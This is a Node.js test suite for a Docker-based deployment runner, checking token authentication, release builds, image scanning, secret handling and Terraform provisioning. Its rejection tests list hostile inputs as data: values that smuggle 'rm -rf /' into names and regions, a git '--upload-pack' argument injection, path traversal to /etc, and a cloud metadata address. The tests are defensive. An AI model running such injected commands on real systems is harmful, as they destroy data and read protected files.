'use strict';
const test = require('node:test');
const assert = require('node:assert');
const fs = require('fs');
const os = require('os');
const path = require('path');
const { createRunner } = require('./server');

const TOKEN = 'test-token-0123456789';
const NAME = 'orbitron-live-dep1';

// A fake `docker` that records its argv and answers inspect/logs like the real CLI. Kubernetes jobs (the kube
// entrypoint) keep their stdin in kube-stdin.json and answer `status` from status.json; FAKE_KUBE=1 makes
// orbitron-live-dep1 the forward of a Kubernetes release, FAKE_KUBE_APPLY=<code> fails the rollout. The files a call
// names (--env-file, --secret) and the build context are copied while docker runs: the runner deletes them afterwards.
function setup(opts = {}) {
    const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'fake-docker-'));
    const log = path.join(dir, 'calls.log');
    const bin = path.join(dir, 'docker');
    fs.writeFileSync(bin, `#!/bin/sh
echo "$@" >> "${log}"
prev=""; for a in "$@"; do
  case "$prev" in
    --env-file) cp "$a" "${dir}/env-file"; ls -l "$a" | cut -c1-10 > "${dir}/env-mode" ;;
    --secret) id=\${a%%,*}; cp "\${a#*src=}" "${dir}/secret-\${id#id=}" ;;
  esac; prev="$a"
done
case "$1" in
  build) rm -rf "${dir}/context"; cp -RP "$prev" "${dir}/context" ;;
  run) [ "$FAKE_RUN_FAILS" = 1 ] && { echo "docker: Error response from daemon" >&2; exit 125; }
    case " $* " in
    *" /usr/local/bin/kube "*)
      cat > "${dir}/kube-stdin.json"
      case " $* " in
        *" apply "*) echo "deployment.apps/api configured"; [ -n "$FAKE_KUBE_APPLY" ] && { echo "--- pods" >&2; echo "api-7d9 0/1 CrashLoopBackOff" >&2; exit "$FAKE_KUBE_APPLY"; } ;;
        *" status "*) cat "${dir}/status.json" 2>/dev/null ;;
        *" orbitron-scanner:latest run "*) cp "${dir}/kube-stdin.json" "${dir}/run-stdin.json" ;;
        *" logs "*) echo "app line 1"; echo "app line 2" ;;
      esac ;;
    *" /usr/local/bin/cloud "*) cat > /dev/null; n=0; while [ "$FAKE_SLOW" = 1 ] && [ ! -f "${dir}/stopped" ] && [ $n -lt 50 ]; do sleep 0.1; n=$((n+1)); done; [ -f "${dir}/stopped" ] && exit 12 ;;
    *" trivy-image "*) cat > "${dir}/image.tar"; [ -n "$FAKE_NO_TRIVY" ] && { echo "unknown tool" >&2; exit 64; }; echo '{"counts":{"CRITICAL":1,"HIGH":2},"total":3,"top":[]}' ;;
    *" -i "*) cat > "${dir}/last.tar"; [ "$FAKE_SLOW" = 1 ] && sleep 5 ;;
  esac ;;
  volume) [ "$2" = inspect ] && [ "$FAKE_NOVOL" = 1 ] && exit 1 ;;
  stop) touch "${dir}/stopped" ;;
  ps) [ "$FAKE_NONODES" = 1 ] || echo "orbitron-control-plane" ;;
  save) echo "IMAGE-TAR" ;;
  exec) case " $* " in *" config dump "*) echo 'snapshotter = "overlayfs"' ;; *" -i "*) cat > "${dir}/imported.tar" ;; esac ;;
  inspect) [ "$FAKE_MISSING" = 1 ] && { echo "Error: No such object" >&2; exit 1; }
    case "$*" in
      *'orbitron.platform"}}|{{index'*) if [ "$FAKE_KUBE" = 1 ]; then echo "kubernetes|api"; else echo "|"; fi ;;
      *) echo "abc123def456|true|2026-01-01T00:00:00Z|running|268435456|500000000|orbitron-app-dep1:v1|0|0|false\${FAKE_KUBE:+|kubernetes}" ;;
    esac ;;
  logs) echo "line one"; echo "line two" >&2 ;;
esac
exit 0
`, { mode: 0o755 });
    const server = createRunner({ token: TOKEN, dockerBin: bin, ...opts });
    return new Promise((resolve) => server.listen(0, '127.0.0.1', () => {
        const base = `http://127.0.0.1:${server.address().port}`;
        const calls = () => (fs.existsSync(log) ? fs.readFileSync(log, 'utf8').trim().split('\n').filter(Boolean) : []);
        const call = (method, route, body, token = TOKEN) => fetch(base + route, {
            method,
            headers: { 'content-type': 'application/json', ...(token ? { authorization: `Bearer ${token}` } : {}) },
            body: body === undefined ? undefined : JSON.stringify(body),
        }).then(async (r) => ({ status: r.status, body: await r.json() }));
        const stdinFile = (n) => require('child_process').execFileSync('tar', ['-xOf', path.join(dir, 'last.tar'), `./${n}`]).toString();
        resolve({ server, dir, call, calls, stdinFile, close: () => { server.closeAllConnections(); server.close(); } });
    }));
}

test('refuses to be created without a strong token', () => {
    assert.throws(() => createRunner({ token: '' }), /RUNNER_TOKEN/);
    assert.throws(() => createRunner({ token: 'short' }), /RUNNER_TOKEN/);
});

test('healthz is open; everything else needs the bearer token', async () => {
    const t = await setup();
    assert.strictEqual((await t.call('GET', '/healthz', undefined, null)).status, 200);
    assert.strictEqual((await t.call('POST', '/v1/restart', { name: NAME }, null)).status, 401);
    assert.strictEqual((await t.call('POST', '/v1/restart', { name: NAME }, 'wrong-token-0123456789')).status, 401);
    assert.strictEqual((await t.call('GET', `/v1/inspect?name=${NAME}`, undefined, 'x')).status, 401);
    assert.deepStrictEqual(t.calls(), []); // nothing reached docker
    t.close();
});

// A fake source host: serves a gzip tarball with a top-level directory, like GitHub's tarball endpoint.
function fakeSource({ withDockerfile = true, status = 200, extra } = {}) {
    const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'fake-src-'));
    const top = path.join(dir, 'acme-api-abc123');
    fs.mkdirSync(top);
    fs.writeFileSync(path.join(top, 'index.js'), 'console.log(1)');
    if (withDockerfile) fs.writeFileSync(path.join(top, 'Dockerfile'), 'FROM node:24-alpine\n');
    if (extra) extra(top);
    require('child_process').execFileSync('tar', ['-czf', path.join(dir, 'src.tgz'), '-C', dir, 'acme-api-abc123']);
    const body = fs.readFileSync(path.join(dir, 'src.tgz'));
    const seen = [];
    const fetchImpl = async (url, init) => {
        seen.push({ url: String(url), headers: init.headers });
        if (String(url).startsWith('http://127.0.0.1:')) return new Response('ok', { status: 200 });
        return new Response(status === 200 ? body : 'nope', { status });
    };
    return { fetchImpl, seen };
}
const REL = { name: NAME, host: 'github', repo: 'acme/api', ref: 'abc123', tag: 'abc123', port: 4510, containerPort: 3000 };

test('release scans the built image with Trivy in a locked-down job, fed by docker save, before running it', async () => {
    const src = fakeSource();
    const t = await setup({ release: true, fetchImpl: src.fetchImpl });
    const r = await t.call('POST', '/v1/release', REL);
    assert.strictEqual(r.status, 200, JSON.stringify(r.body));
    assert.strictEqual(r.body.imageScan.available, true);
    assert.strictEqual(r.body.imageScan.code, 0);
    assert.deepStrictEqual(JSON.parse(r.body.imageScan.stdout).counts, { CRITICAL: 1, HIGH: 2 });
    assert.strictEqual(typeof r.body.imageScan.ms, 'number');
    assert.strictEqual(fs.readFileSync(path.join(t.dir, 'image.tar'), 'utf8').trim(), 'IMAGE-TAR');
    const c = t.calls();
    const save = c.indexOf('save orbitron-app-dep1:abc123');
    const scan = c.findIndex((x) => x.endsWith(' orbitron-scanner:latest trivy-image'));
    const run = c.findIndex((x) => x.startsWith('run -d'));
    assert.ok(save > 0 && scan > 0 && run > scan, c.join('\n'));
    for (const flag of ['--network none', '--read-only', '--cap-drop ALL', '--pull never', '--user 10001:10001']) assert.ok(c[scan].includes(flag), flag);
    t.close();
});

test('a scanner image without Trivy answers code 64 and the release still runs', async () => {
    const src = fakeSource();
    process.env.FAKE_NO_TRIVY = '1';
    const t = await setup({ release: true, fetchImpl: src.fetchImpl });
    try {
        const r = await t.call('POST', '/v1/release', REL);
        assert.strictEqual(r.body.ok, true);
        assert.strictEqual(r.body.imageScan.code, 64);
        assert.match(r.body.imageScan.stderr, /unknown tool/);
    } finally {
        delete process.env.FAKE_NO_TRIVY;
        t.close();
    }
});

test('release builds the repository at the ref from the fixed host and runs it locked down', async () => {
    const src = fakeSource();
    const t = await setup({ release: true, fetchImpl: src.fetchImpl });
    const r = await t.call('POST', '/v1/release', { ...REL, token: 'ghp_secret', image: 'evil/img', privileged: true });
    assert.strictEqual(r.status, 200, JSON.stringify(r.body));
    assert.strictEqual(r.body.ok, true);
    assert.strictEqual(r.body.image, 'orbitron-app-dep1:abc123');
    assert.strictEqual(r.body.dockerfile, 'repository');
    assert.strictEqual(src.seen[0].url, 'https://api.github.com/repos/acme/api/tarball/abc123');
    assert.strictEqual(src.seen[0].headers.Authorization, 'Bearer ghp_secret');
    const c = t.calls();
    assert.ok(c[0].startsWith(`build --label orbitron.release=${NAME} -t orbitron-app-dep1:abc123 `));
    const run = c.find((x) => x.startsWith('run -d'));
    assert.ok(run.includes('-p 0.0.0.0:4510:3000') && run.includes('--memory 512m') && run.includes('--security-opt no-new-privileges') && run.includes('--cap-drop NET_RAW'));
    assert.ok(run.endsWith(' orbitron-app-dep1:abc123'));
    const joined = c.join('\n');
    assert.ok(!joined.includes('evil/img') && !joined.includes('privileged') && !joined.includes('ghp_secret'));
    t.close();
});

test('RELEASE_BIND publishes released apps on that host address only', async () => {
    const src = fakeSource();
    const t = await setup({ release: true, releaseBind: '127.0.0.1', fetchImpl: src.fetchImpl });
    try {
        const r = await t.call('POST', '/v1/release', REL);
        assert.strictEqual(r.status, 200, JSON.stringify(r.body));
        assert.ok(t.calls().some((c) => c.startsWith('run -d') && c.includes('-p 127.0.0.1:4510:3000')));
    } finally {
        t.close();
    }
});

test('release writes the supplied Dockerfile only when the repository has none', async () => {
    const src = fakeSource({ withDockerfile: false });
    const t = await setup({ release: true, fetchImpl: src.fetchImpl });
    const missing = await t.call('POST', '/v1/release', REL);
    assert.strictEqual(missing.status, 422);
    const r = await t.call('POST', '/v1/release', { ...REL, dockerfile: 'FROM node:24-alpine\nCMD ["node","index.js"]\n' });
    assert.strictEqual(r.status, 200);
    assert.strictEqual(r.body.dockerfile, 'generated');
    t.close();
});

test('release is off unless the runner enables it, and validates every field before any download', async () => {
    const off = await setup();
    assert.strictEqual((await off.call('POST', '/v1/release', REL)).status, 403);
    off.close();
    const src = fakeSource();
    const t = await setup({ release: true, fetchImpl: src.fetchImpl });
    const bad = [
        { ...REL, host: 'evil.example.com' },
        // names an object would answer to on its own: they must not reach a function
        { ...REL, host: 'constructor' },
        { ...REL, host: '__proto__' },
        { ...REL, host: 'toString' },
        { ...REL, host: ['github'] },
        { ...REL, repo: '../../etc' },
        { ...REL, repo: 'acme/..' },
        { ...REL, ref: '--upload-pack=x;' },
        { ...REL, ref: 'a/../b' },
        { ...REL, tag: 'UPPER' },
        { ...REL, port: 22 },
        { ...REL, containerPort: 0 },
        { ...REL, memoryMb: 99999 },
        { ...REL, name: 'nginx' },
        { ...REL, token: 'has space' },
        { ...REL, directory: '../outside' },
        { ...REL, directory: '/etc' },
        { ...REL, directory: 'apps/./api' },
        { ...REL, directory: 'apps/api/' },
        { ...REL, directory: 'has space' },
        { ...REL, directory: 7 },
    ];
    for (const b of bad) assert.strictEqual((await t.call('POST', '/v1/release', b)).status, 400, JSON.stringify(b));
    assert.deepStrictEqual(src.seen, []);
    assert.deepStrictEqual(t.calls(), []);
    t.close();
});

test('the ignore file sent with a generated Dockerfile takes the place of the one the repository has', async () => {
    const dockerfile = 'FROM node:24-alpine\nCOPY . .\n';
    const build = async (extra, body) => {
        const t = await setup({ release: true, fetchImpl: fakeSource({ withDockerfile: false, extra }).fetchImpl });
        try {
            assert.strictEqual((await t.call('POST', '/v1/release', { ...REL, dockerfile, ...body })).status, 200);
            return (name) => { try { return fs.readFileSync(path.join(t.dir, 'context', name), 'utf8'); } catch { return null; } };
        } finally { t.close(); }
    };
    const own = (top) => fs.writeFileSync(path.join(top, '.dockerignore'), '*\n!target/*.jar\n');
    // Docker reads Dockerfile.dockerignore instead of .dockerignore; the repository's file stays as it is
    const replaced = await build(own, { dockerignore: '.git\n' });
    assert.strictEqual(replaced('Dockerfile.dockerignore'), '.git\n');
    assert.strictEqual(replaced('.dockerignore'), '*\n!target/*.jar\n');
    const none = await build(undefined, { dockerignore: '.git\n' });
    assert.strictEqual(none('.dockerignore'), '.git\n');
    assert.strictEqual(none('Dockerfile.dockerignore'), null);
    const kept = await build(own, {});
    assert.strictEqual(kept('Dockerfile.dockerignore'), null);
});

test('a link in the repository cannot lead a generated file out of the source', async () => {
    const outside = fs.mkdtempSync(path.join(os.tmpdir(), 'outside-'));
    for (const name of ['Dockerfile', '.dockerignore']) {
        const target = path.join(outside, name);
        const src = fakeSource({ withDockerfile: false, extra: (top) => fs.symlinkSync(target, path.join(top, name)) });
        const t = await setup({ release: true, fetchImpl: src.fetchImpl });
        try {
            const r = await t.call('POST', '/v1/release', { ...REL, dockerfile: 'FROM scratch\n', dockerignore: '.git\n' });
            assert.strictEqual(r.status, 422, JSON.stringify(r.body));
            assert.match(r.body.error, new RegExp(`${name} .*link`));
            assert.ok(!fs.existsSync(target), `${name} was written outside the source`);
            assert.ok(!t.calls().some((c) => c.startsWith('build ')));
        } finally { t.close(); }
    }
});

test('release builds one folder of a monorepo; a missing folder or a link out of the source is refused', async () => {
    const src = fakeSource({
        withDockerfile: false,
        extra: (top) => {
            fs.mkdirSync(path.join(top, 'apps', 'api'), { recursive: true });
            fs.writeFileSync(path.join(top, 'apps', 'api', 'server.js'), 'console.log(1)');
            fs.symlinkSync('/etc', path.join(top, 'apps', 'escape'));
        },
    });
    const t = await setup({ release: true, fetchImpl: src.fetchImpl });
    try {
        const dockerfile = 'FROM node:24-alpine\nCMD ["node","server.js"]\n';
        const r = await t.call('POST', '/v1/release', { ...REL, directory: 'apps/api', dockerfile });
        assert.strictEqual(r.status, 200, JSON.stringify(r.body));
        assert.strictEqual(r.body.dockerfile, 'generated');
        const build = t.calls().find((c) => c.startsWith('build '));
        assert.ok(build.endsWith(`${path.sep}apps${path.sep}api`), build);

        const missing = await t.call('POST', '/v1/release', { ...REL, directory: 'apps/web', dockerfile });
        assert.strictEqual(missing.status, 422);
        assert.match(missing.body.error, /no folder apps\/web/);
        const escape = await t.call('POST', '/v1/release', { ...REL, directory: 'apps/escape', dockerfile });
        assert.strictEqual(escape.status, 422);
        assert.strictEqual(t.calls().filter((c) => c.startsWith('build ')).length, 1);
    } finally {
        t.close();
    }
});

test('a missing or private source archive is explained', async () => {
    const src = fakeSource({ status: 404 });
    const t = await setup({ release: true, fetchImpl: src.fetchImpl });
    const r = await t.call('POST', '/v1/release', REL);
    assert.strictEqual(r.status, 422);
    assert.match(r.body.error, /token/);
    t.close();
});

test('run only accepts images built for the same deployment', async () => {
    const t = await setup({ release: true });
    assert.strictEqual((await t.call('POST', '/v1/run', { name: NAME, image: 'nginx:alpine', port: 4510, containerPort: 80 })).status, 400);
    assert.strictEqual((await t.call('POST', '/v1/run', { name: NAME, image: 'orbitron-app-other:v1', port: 4510, containerPort: 80 })).status, 400);
    const r = await t.call('POST', '/v1/run', { name: NAME, image: 'orbitron-app-dep1:v1', port: 4510, containerPort: 8080 });
    assert.strictEqual(r.status, 200);
    assert.ok(t.calls().some((c) => c.startsWith('run -d') && c.endsWith(' orbitron-app-dep1:v1') && c.includes('-p 0.0.0.0:4510:8080')));
    t.close();
});

// Values an app is given; none of them may appear in a docker argument, which any process list on the host shows.
const ENV = { DATABASE_URL: 'postgres://app:s3cret-pw@db:5432/app', GREETING: 'hello world = "quoted" #1' };
const noValueIn = (calls) => { const all = calls.join('\n'); for (const v of Object.values(ENV)) assert.ok(!all.includes(v), all); assert.ok(!all.includes('s3cret-pw')); };
const leftovers = () => fs.readdirSync(os.tmpdir()).filter((f) => f.startsWith('orbitron-env-'));

test('a release gives the app its variables through a private file that is gone afterwards', async () => {
    const src = fakeSource();
    const t = await setup({ release: true, fetchImpl: src.fetchImpl });
    try {
        const r = await t.call('POST', '/v1/release', { ...REL, env: ENV });
        assert.strictEqual(r.status, 200, JSON.stringify(r.body));
        assert.strictEqual(fs.readFileSync(path.join(t.dir, 'env-file'), 'utf8'), `DATABASE_URL=${ENV.DATABASE_URL}\nGREETING=${ENV.GREETING}\n`);
        assert.strictEqual(fs.readFileSync(path.join(t.dir, 'env-mode'), 'utf8').trim(), '-rw-------');
        const run = t.calls().find((c) => c.startsWith('run -d'));
        // the platform's PORT comes after the file, so it wins
        assert.ok(run.indexOf('--env-file ') > 0 && run.indexOf('-e PORT=3000') > run.indexOf('--env-file '), run);
        noValueIn(t.calls());
        assert.deepStrictEqual(leftovers(), []);
        assert.ok(!JSON.stringify(r.body).includes('s3cret-pw'));
    } finally {
        t.close();
    }
});

test('the build can read each variable as a secret, outside the source, and a changed value rebuilds a generated Dockerfile', async () => {
    const src = fakeSource({ withDockerfile: false });
    const t = await setup({ release: true, fetchImpl: src.fetchImpl });
    try {
        const dockerfile = 'FROM node:24-alpine\nCMD ["node","index.js"]\n';
        await t.call('POST', '/v1/release', { ...REL, dockerfile, env: ENV });
        await t.call('POST', '/v1/release', { ...REL, dockerfile, env: { ...ENV } });
        await t.call('POST', '/v1/release', { ...REL, dockerfile, env: { ...ENV, GREETING: 'changed' } });
        const builds = t.calls().filter((c) => c.startsWith('build '));
        assert.match(builds[0], /--secret id=DATABASE_URL,src=\S+ --secret id=GREETING,src=\S+/);
        assert.strictEqual(fs.readFileSync(path.join(t.dir, 'secret-DATABASE_URL'), 'utf8'), ENV.DATABASE_URL);
        const context = builds[0].split(' ').pop();
        assert.ok(!/src=(\S+?)(,|\s)/.exec(builds[0])[1].startsWith(context), 'the build context must not hold the values');
        // BuildKit leaves secrets out of its cache key: this argument is what makes a changed value build again
        const version = builds.map((b) => /--build-arg ORBITRON_VARIABLES=([0-9a-f]{16}) /.exec(b)[1]);
        assert.strictEqual(version[0], version[1]);
        assert.notStrictEqual(version[0], version[2]);
        noValueIn(t.calls());
        assert.deepStrictEqual(leftovers(), []);

        // a repository's own Dockerfile gets the secrets too, without an argument it does not declare
        const own = await setup({ release: true, fetchImpl: fakeSource().fetchImpl });
        await own.call('POST', '/v1/release', { ...REL, env: ENV });
        const build = own.calls().find((c) => c.startsWith('build '));
        assert.ok(build.includes('--secret id=GREETING,src=') && !build.includes('--build-arg'), build);
        own.close();
    } finally {
        t.close();
    }
});

test('without variables a release uses no file, no secret and no build argument', async () => {
    const src = fakeSource();
    const t = await setup({ release: true, fetchImpl: src.fetchImpl });
    try {
        for (const env of [undefined, {}]) assert.strictEqual((await t.call('POST', '/v1/release', { ...REL, env })).status, 200);
        assert.ok(!/--env-file|--secret|--build-arg/.test(t.calls().join('\n')));
    } finally {
        t.close();
    }
});

test('run gives an earlier image its variables too, and removes the file when docker fails', async () => {
    const t = await setup({ release: true });
    try {
        const body = { name: NAME, image: 'orbitron-app-dep1:v1', port: 4510, containerPort: 8080, env: ENV };
        assert.strictEqual((await t.call('POST', '/v1/run', body)).status, 200);
        assert.match(fs.readFileSync(path.join(t.dir, 'env-file'), 'utf8'), /^DATABASE_URL=/);
        noValueIn(t.calls());
        await withEnv({ FAKE_RUN_FAILS: '1' }, async () => {
            const r = await t.call('POST', '/v1/run', body);
            assert.strictEqual(r.status, 500);
            assert.ok(!r.body.error.includes('s3cret-pw'));
        });
        assert.deepStrictEqual(leftovers(), []);
    } finally {
        t.close();
    }
});

test('variables are checked before anything is downloaded, and an error names the variable, never its value', async () => {
    const src = fakeSource();
    const t = await setup({ release: true, fetchImpl: src.fetchImpl });
    const many = Object.fromEntries(Array.from({ length: 101 }, (_, i) => [`V${i}`, 'x']));
    const cases = [
        [[], /env must be/],
        ['A=1', /env must be/],
        [{ 'has space': 'top-secret' }, /not a valid variable name/],
        [{ '1ST': 'top-secret' }, /not a valid variable name/],
        [{ 'A=B': 'top-secret' }, /not a valid variable name/],
        [{ A: 7 }, /A must be text/],
        [{ A: 'top-secret\nB=1' }, /A has a line break/],
        [{ A: 'top-secret\r' }, /A has a line break/],
        [{ A: 'top-secret\0' }, /A has a line break/],
        [{ A: 'x'.repeat(16 * 1024 + 1) }, /A is larger than 16 KB/],
        [{ PORT: '1' }, /PORT is set by the runner/],
        [{ PATH: '/x' }, /PATH is set by the image/],
        [many, /at most 100/],
        [Object.fromEntries(Array.from({ length: 5 }, (_, i) => [`V${i}`, 'x'.repeat(15 * 1024)])), /larger than 64 KB together/],
    ];
    try {
        for (const [env, why] of cases) {
            for (const [route, body] of [['/v1/release', REL], ['/v1/run', { name: NAME, image: 'orbitron-app-dep1:v1', port: 4510, containerPort: 80 }]]) {
                const r = await t.call('POST', route, { ...body, env });
                assert.strictEqual(r.status, 400, `${route} ${why}`);
                assert.match(r.body.error, why);
                assert.ok(!r.body.error.includes('top-secret'));
            }
        }
        assert.deepStrictEqual(src.seen, []);
        assert.deepStrictEqual(t.calls(), []);
    } finally {
        t.close();
    }
});

test('probe only reaches the published port range on the configured host', async () => {
    const src = fakeSource();
    const t = await setup({ fetchImpl: src.fetchImpl, probeHost: '127.0.0.1' });
    assert.strictEqual((await t.call('GET', '/v1/probe?port=22')).status, 400);
    assert.strictEqual((await t.call('GET', '/v1/probe?port=4510&path=http://evil')).status, 400);
    const r = await t.call('GET', '/v1/probe?port=4510&path=/health');
    assert.strictEqual(r.body.reachable, true);
    assert.strictEqual(r.body.status, 200);
    assert.strictEqual(src.seen[0].url, 'http://127.0.0.1:4510/health');
    t.close();
});

test('remove can also delete the images of a deployment', async () => {
    const t = await setup();
    const r = await t.call('POST', '/v1/remove', { name: NAME, images: true });
    assert.strictEqual(r.status, 200);
    assert.ok(t.calls().includes(`image ls -q --filter label=orbitron.release=${NAME}`));
    t.close();
});

test('rejects anything outside the allow-list without invoking docker', async () => {
    const t = await setup();
    const bad = [
        ['POST', '/v1/remove', { name: '../../etc' }],
        ['POST', '/v1/restart', { name: 'orbitron-live-X; rm -rf /' }],
        ['POST', '/v1/update', { name: NAME, memoryMb: 4096 }],
        ['POST', '/v1/update', { name: NAME, memoryMb: 10 }],
        ['POST', '/v1/update', { name: NAME, cpus: 64 }],
        ['POST', '/v1/update', { name: NAME }],
        ['GET', '/v1/inspect?name=nginx', undefined],
        ['GET', '/v1/logs?name=--all', undefined],
    ];
    for (const [m, route, body] of bad) {
        const r = await t.call(m, route, body);
        assert.strictEqual(r.status, 400, `${m} ${route} ${JSON.stringify(body ?? "").slice(0, 60)} -> ${r.status}`);
    }
    assert.deepStrictEqual(t.calls(), []);
    t.close();
});

test('update builds memory/cpu flags within the ceilings', async () => {
    const t = await setup();
    assert.strictEqual((await t.call('POST', '/v1/update', { name: NAME, memoryMb: 1024, cpus: 2 })).status, 200);
    const c = t.calls();
    assert.ok(c[0].startsWith('inspect --format')); // a container release, not the forward of a Kubernetes one
    assert.deepStrictEqual(c.slice(1), [`update --memory=1024m --memory-swap=1024m --cpus=2 ${NAME}`]);
    t.close();
});

test('inspect and logs return parsed data', async () => {
    const t = await setup();
    const i = await t.call('GET', `/v1/inspect?name=${NAME}`);
    assert.deepStrictEqual(i.body, { id: 'abc123def456', running: true, startedAt: '2026-01-01T00:00:00Z', status: 'running', memBytes: 268435456, nanoCpus: 500000000, image: 'orbitron-app-dep1:v1', restartCount: 0, exitCode: 0, oomKilled: false });
    const l = await t.call('GET', `/v1/logs?name=${NAME}&tail=999`);
    assert.deepStrictEqual(l.body.logs, ['line one', 'line two']);
    assert.ok(t.calls().includes(`logs --tail 200 ${NAME}`)); // tail is clamped
    t.close();
});

test('a missing container is a 404', async () => {
    process.env.FAKE_MISSING = '1';
    const t = await setup();
    assert.strictEqual((await t.call('GET', `/v1/inspect?name=${NAME}`)).status, 404);
    delete process.env.FAKE_MISSING;
    t.close();
});

test('scan runs one allow-listed tool in a locked-down job and returns its output', async () => {
    const t = await setup();
    const r = await t.call('POST', '/v1/scan', { tool: 'checkov', files: [{ name: 'terraform/main.tf', content: 'x' }], image: 'evil/img', network: 'host' });
    assert.strictEqual(r.status, 200);
    assert.strictEqual(r.body.available, true);
    const run = t.calls().find((c) => c.startsWith('run '));
    for (const flag of ['--rm', '--pull never', '--network none', '--read-only', '--cap-drop ALL', 'no-new-privileges', '--pids-limit 256', '--memory 1g', '--user 10001:10001', 'size=512m']) {
        assert.ok(run.includes(flag), `missing ${flag} in: ${run}`);
    }
    assert.ok(run.endsWith('orbitron-scanner:latest checkov'));
    assert.ok(!run.includes('evil/img') && !run.includes('host') && !run.includes('-e ') && !run.includes('-v '));
    t.close();
});

test('only validate gets network access (provider download); the others run with none', async () => {
    const t = await setup();
    await t.call('POST', '/v1/scan', { tool: 'validate', files: [{ name: 'main.tf', content: 'x' }] });
    await t.call('POST', '/v1/scan', { tool: 'hadolint', files: [{ name: 'Dockerfile', content: 'FROM x' }] });
    const runs = t.calls().filter((c) => c.startsWith('run '));
    assert.ok(runs[0].includes('--network bridge') && runs[0].endsWith(' validate'));
    assert.ok(runs[0].includes('size=1536m') && runs[0].includes('--memory 3g')); // room for provider binaries
    assert.ok(runs[1].includes('--network none') && runs[1].endsWith(' hadolint'));
    t.close();
});

test('scan rejects unknown tools, traversal paths and oversized or excessive artifacts without running docker', async () => {
    const t = await setup();
    const ok = [{ name: 'main.tf', content: 'x' }];
    const bad = [
        { tool: 'sh', files: ok },
        { tool: 'checkov', files: [] },
        { tool: 'checkov', files: [{ name: '../etc/passwd', content: 'x' }] },
        { tool: 'checkov', files: [{ name: '/abs/path', content: 'x' }] },
        { tool: 'checkov', files: [{ name: 'a.tf', content: 'x'.repeat(300 * 1024) }] },
        { tool: 'checkov', files: Array.from({ length: 51 }, (_, i) => ({ name: `f${i}.tf`, content: 'x' })) },
        { tool: 'checkov', files: [{ name: 'a.tf', content: 5 }] },
    ];
    for (const b of bad) assert.strictEqual((await t.call('POST', '/v1/scan', b)).status, 400, JSON.stringify(b).slice(0, 80));
    assert.deepStrictEqual(t.calls(), []);
    t.close();
});

const PROV = { provision: true, provisionEndpoint: 'http://localstack:4566', provisionNetwork: 'orb-net' };
const TF = [{ name: 'main.tf', content: 'resource "aws_s3_bucket" "b" {}' }];

test('provisioning is disabled unless the runner itself enables it', async () => {
    const t = await setup();
    const r = await t.call('POST', '/v1/provision', { action: 'plan', deployId: 'DEP-1', files: TF });
    assert.strictEqual(r.status, 403);
    assert.deepStrictEqual(t.calls(), []);
    t.close();
});

test('plan runs in a locked-down job with a tmpfs state (no state yet), fixed network, dummy credentials and a runner-generated override', async () => {
    process.env.FAKE_NOVOL = '1';
    const t = await setup(PROV);
    const r = await t.call('POST', '/v1/provision', { action: 'plan', deployId: 'DEP-1', files: TF, region: 'eu-west-1', image: 'evil', network: 'host', endpoint: 'http://169.254.169.254', env: { X: 'y' } });
    assert.strictEqual(r.status, 200);
    const run = t.calls().find((c) => c.startsWith('run '));
    for (const f of ['--network orb-net', '--read-only', '--cap-drop ALL', 'no-new-privileges', '--user 10001:10001', '--pull never', '--tmpfs /state:', '-e AWS_ACCESS_KEY_ID=test', '-e AWS_DEFAULT_REGION=eu-west-1', '--entrypoint /usr/local/bin/provision']) {
        assert.ok(run.includes(f), `missing ${f} in ${run}`);
    }
    assert.ok(run.endsWith('orbitron-scanner:latest plan'));
    assert.ok(!run.includes('evil') && !run.includes('host ') && !run.includes('169.254') && !run.includes('-v '));
    delete process.env.FAKE_NOVOL;
    const override = t.stdinFile('orbitron_override.tf');
    assert.ok(override.includes('http://localstack:4566') && override.includes('eu-west-1') && !override.includes('169.254'));
    assert.ok(t.stdinFile('main.tf').includes('aws_s3_bucket'));
    t.close();
});

test('apply uses the per-deployment state volume; a caller-supplied override file is replaced', async () => {
    const t = await setup(PROV);
    const files = [...TF, { name: 'orbitron_override.tf', content: 'provider "aws" { endpoints { s3 = "https://real.aws" } }' }];
    const r = await t.call('POST', '/v1/provision', { action: 'apply', deployId: 'DEP-1', files, approved: true });
    assert.strictEqual(r.status, 200);
    const run = t.calls().find((c) => c.startsWith('run '));
    assert.ok(run.includes('-v orbitron-prov-DEP-1:/state') && run.endsWith(' apply'));
    assert.ok(!t.stdinFile('orbitron_override.tf').includes('real.aws'));
    t.close();
});

test('apply and destroy require approved=true on the runner too', async () => {
    const t = await setup(PROV);
    for (const action of ['apply', 'destroy']) {
        for (const approved of [undefined, false, 'true', 1]) {
            const r = await t.call('POST', '/v1/provision', { action, deployId: 'DEP-1', files: TF, approved });
            assert.strictEqual(r.status, 400, `${action} approved=${approved}`);
        }
    }
    assert.deepStrictEqual(t.calls(), []);
    t.close();
});

test('provision rejects bad ids, regions, actions and non-.tf files without running docker', async () => {
    const t = await setup(PROV);
    const bad = [
        { action: 'plan', deployId: '../x', files: TF },
        { action: 'plan', deployId: 'a b', files: TF },
        { action: 'plan', deployId: 'DEP-1', files: TF, region: 'us-east-1; rm -rf /' },
        { action: 'shell', deployId: 'DEP-1', files: TF },
        { action: 'plan', deployId: 'DEP-1', files: [{ name: 'run.sh', content: 'x' }] },
        { action: 'plan', deployId: 'DEP-1', files: [{ name: '../a.tf', content: 'x' }] },
        { action: 'plan', deployId: 'DEP-1', files: [] },
    ];
    for (const b of bad) assert.strictEqual((await t.call('POST', '/v1/provision', b)).status, 400, JSON.stringify(b).slice(0, 70));
    assert.deepStrictEqual(t.calls(), []);
    t.close();
});

test('destroy with no state volume reports it without starting a job; with one it destroys then removes the volume', async () => {
    process.env.FAKE_NOVOL = '1';
    let t = await setup(PROV);
    const none = await t.call('POST', '/v1/provision', { action: 'destroy', deployId: 'DEP-1', approved: true });
    assert.strictEqual(none.body.code, 20);
    assert.ok(!t.calls().some((c) => c.startsWith('run ')));
    t.close();
    delete process.env.FAKE_NOVOL;

    t = await setup(PROV);
    const ok = await t.call('POST', '/v1/provision', { action: 'destroy', deployId: 'DEP-1', approved: true });
    assert.strictEqual(ok.body.code, 0);
    const c = t.calls();
    assert.ok(c.some((x) => x.startsWith('run ') && x.includes('-v orbitron-prov-DEP-1:/state') && x.endsWith(' destroy')));
    assert.ok(c.includes('volume rm -f orbitron-prov-DEP-1'));
    t.close();
});

test('the emulator endpoint must be a local emulator host', async () => {
    const t = await setup({ ...PROV, provisionEndpoint: 'https://s3.amazonaws.com' });
    assert.strictEqual((await t.call('POST', '/v1/provision', { action: 'plan', deployId: 'DEP-1', files: TF })).status, 400);
